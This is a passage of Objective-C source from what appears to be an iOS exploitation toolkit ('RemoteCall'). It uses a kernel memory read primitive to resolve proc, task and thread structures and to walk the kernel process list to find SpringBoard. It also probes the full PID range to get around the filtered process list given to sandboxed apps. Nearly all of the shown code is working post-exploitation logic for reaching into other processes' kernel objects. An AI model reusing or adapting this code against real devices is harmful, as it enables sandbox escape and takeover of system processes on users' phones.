    // The file/vnode/sandbox fields are not proven by this
    // resolver (see the layout header): the flag stays 0 and the
    // fields stay zeroed. A future proof may only set the flag
    // after deriving every field from already-validated objects.
    layout.fileOffsetsReady = 0;
    if (!RCResolveProc(&layout, getpid(), &layout.self_proc, error) ||
        !RCResolveTaskAndThread(&layout, error) ||
        !RCResolveIPC(&layout, error) ||
        !RCResolveProcNames(&layout, error) ||
        (layout.target == RCDemoTargetDuo &&
         !RCResolveSharedCacheSlide(&layout, error))) {
        memset(&gLayout, 0, sizeof(gLayout));
        gLayoutReady = NO;
        return NO;
    }
    gLayout = layout;
    gLayoutReady = YES;
    return YES;
}

RCDemoTarget RCDemoCurrentTarget(void)
{
    return gLayoutReady ? gLayout.target : RCDemoTargetUnsupported;
}

const RCDemoLayout *RCDemoCurrentLayout(void)
{
    return gLayoutReady ? &gLayout : NULL;
}

BOOL RCDemoResolveProcByPID(pid_t pid, uint64_t *proc, NSString **error)
{
    if (!gLayoutReady || pid <= 0 || !proc) {
        return RCFail(error, @"RemoteCall layout is not ready");
    }
    return RCResolveProc(&gLayout, pid, proc, error);
}

BOOL RCDemoResolveTaskForProc(uint64_t proc, uint64_t *task,
                              NSString **error)
{
    if (!gLayoutReady || !RCKernelPointer(proc, gLayout.kernel_va_bits) ||
        !task) {
        return RCFail(error, @"RemoteCall layout is not ready");
    }
    uint64_t procRO = 0;
    uint64_t candidate = 0;
    uint64_t thread = 0;
    uint64_t tro = 0;
    uint64_t ownerProc = 0;
    uint64_t ownerTask = 0;
    uint64_t predecessor = 0;
    if (!RCReadPointer(proc + gLayout.proc_ro, gLayout.kernel_va_bits,
                       &procRO) ||
        !RCReadPointer(procRO + gLayout.proc_ro_task,
                       gLayout.kernel_va_bits, &candidate) ||
        !RCReadPointer(candidate + gLayout.task_threads,
                       gLayout.kernel_va_bits, &thread) ||
        !RCReadPointer(thread + gLayout.thread_t_tro,
                       gLayout.kernel_va_bits, &tro) ||
        !RCReadPointer(tro + gLayout.thread_ro_proc,
                       gLayout.kernel_va_bits, &ownerProc) ||
        !RCReadPointer(tro + gLayout.thread_ro_task,
                       gLayout.kernel_va_bits, &ownerTask) ||
        !RCReadPointer(thread + gLayout.thread_task_threads + 8,
                       gLayout.kernel_va_bits, &predecessor) ||
        ownerProc != proc || ownerTask != candidate ||
        predecessor != candidate + gLayout.task_threads) {
        return RCFail(error, @"proc/task/thread relationship did not match");
    }
    *task = candidate;
    return YES;
}

pid_t RCDemoPIDForName(const char *name)
{
    if (!name || !*name) return -1;
    BOOL springBoard = strcmp(name, "SpringBoard") == 0;
    if (springBoard && gSpringBoardPID > 1 && gLayoutReady) {
        uint64_t proc = 0;
        if (RCResolveProc(&gLayout, gSpringBoardPID, &proc, NULL) &&
            proc == gSpringBoardProc) return gSpringBoardPID;
        gSpringBoardPID = -1;
        gSpringBoardProc = 0;
    }
    int bytes = proc_listpids(RCProcAllPIDs, 0, NULL, 0);
    if (bytes > 0) {
        NSMutableData *storage =
            [NSMutableData dataWithLength:(NSUInteger)bytes];
        bytes = proc_listpids(RCProcAllPIDs, 0, storage.mutableBytes, bytes);
        if (bytes > 0) {
            pid_t *pids = storage.mutableBytes;
            size_t count = (size_t)bytes / sizeof(*pids);
            for (size_t index = 0; index < count; ++index) {
                if (pids[index] <= 1) continue;
                char processName[64] = {0};
                if (proc_name(pids[index], processName,
                              sizeof(processName)) > 0 &&
                    strcmp(processName, name) == 0) {
                    if (springBoard) {
                        gSpringBoardPID = pids[index];
                        RCResolveProc(&gLayout, gSpringBoardPID,
                                      &gSpringBoardProc, NULL);
                    }
                    return pids[index];
                }
            }
        }
    }

    // Third-party apps can receive a filtered process list. proc_name still
    // accepts a caller-supplied PID, so probe the Darwin PID range without a
    // kernel read. SpringBoard is normally found in the first range.
    static const pid_t limits[] = {4096, 99999};
    pid_t first = 2;
    for (size_t range = 0; range < sizeof(limits) / sizeof(limits[0]);
         ++range) {
        for (pid_t pid = first; pid <= limits[range]; ++pid) {
            char processName[64] = {0};
            if (proc_name(pid, processName, sizeof(processName)) > 0 &&
                strcmp(processName, name) == 0) {
                if (springBoard) {
                    gSpringBoardPID = pid;
                    RCResolveProc(&gLayout, gSpringBoardPID,
                                  &gSpringBoardProc, NULL);
                }
                return pid;
            }
        }
        first = limits[range] + 1;
    }
    if (!gLayoutReady || gLayout.proc_name_count == 0) return -1;

    size_t wantedSize = strnlen(name, 63) + 1;
    if (wantedSize < 2 || wantedSize > 64) return -1;

    // Processes started after this app sit on the newer side of the
    // list (new entries are inserted at the head). Walk le_prev
    // first: it yields link-field addresses, so the proc base is
    // link - proc_list_next. A target that (re)started after the
    // app — a relaunched SpringBoard, for instance — is only
    // reachable this way; the older-process walk below can never
    // see it.
    {
        uint64_t link = 0;
        if (RCReadPointer(gLayout.self_proc + gLayout.proc_list_next + 8,
                          gLayout.kernel_va_bits, &link)) {
            for (unsigned count = 0; count < 4096 && link; ++count) {
                uint64_t candidate = link - gLayout.proc_list_next;
                if (candidate == gLayout.self_proc ||
                    !RCKernelPointer(candidate, gLayout.kernel_va_bits)) {
                    break;
                }
                uint32_t pid = UINT32_MAX;
                if (!RCRead(candidate + gLayout.proc_pid, &pid,
                            sizeof(pid)) || pid > 99999) break;
                BOOL matched = NO;
                for (uint32_t index = 0;
                     index < gLayout.proc_name_count; ++index) {
                    char processName[64] = {0};
                    if (!RCRead(candidate + gLayout.proc_name[index],
                                processName, wantedSize)) break;
                    if (memcmp(processName, name, wantedSize) == 0) {
                        matched = YES;
                        break;
                    }
                }
                if (matched) {
                    if (springBoard) {
                        gSpringBoardPID = (pid_t)pid;
                        gSpringBoardProc = candidate;
                    }
                    return (pid_t)pid;
                }
                uint64_t nextLink = 0;
                if (!RCReadPointer(candidate + gLayout.proc_list_next + 8,
                                   gLayout.kernel_va_bits, &nextLink) ||
                    nextLink == link) break;
                link = nextLink;
            }
        }
    }

    // New processes are inserted at the process-list head. Start at this app
    // and follow older processes. SpringBoard predates the app, so this never
    // needs a global list-head address or an unowned starting pointer.
    uint64_t proc = gLayout.self_proc;
    for (unsigned count = 0; count < 4096 && proc; ++count) {
        uint32_t pid = UINT32_MAX;
        if (!RCRead(proc + gLayout.proc_pid, &pid, sizeof(pid)) ||
            pid > 99999) break;
        for (uint32_t index = 0; index < gLayout.proc_name_count; ++index) {
            char processName[64] = {0};
            if (!RCRead(proc + gLayout.proc_name[index], processName,
                        wantedSize)) return -1;
            if (memcmp(processName, name, wantedSize) == 0) {
                if (springBoard) {
                    gSpringBoardPID = (pid_t)pid;
                    gSpringBoardProc = proc;
                }
                return (pid_t)pid;
            }
        }
        uint64_t next = 0;
        if (!RCReadPointer(proc + gLayout.proc_list_next,
                           gLayout.kernel_va_bits, &next) ||
            next == proc) break;
        proc = next;
    }
    NSLog(@"[Demo] proc walk did not find %s", name);
    return -1;
}
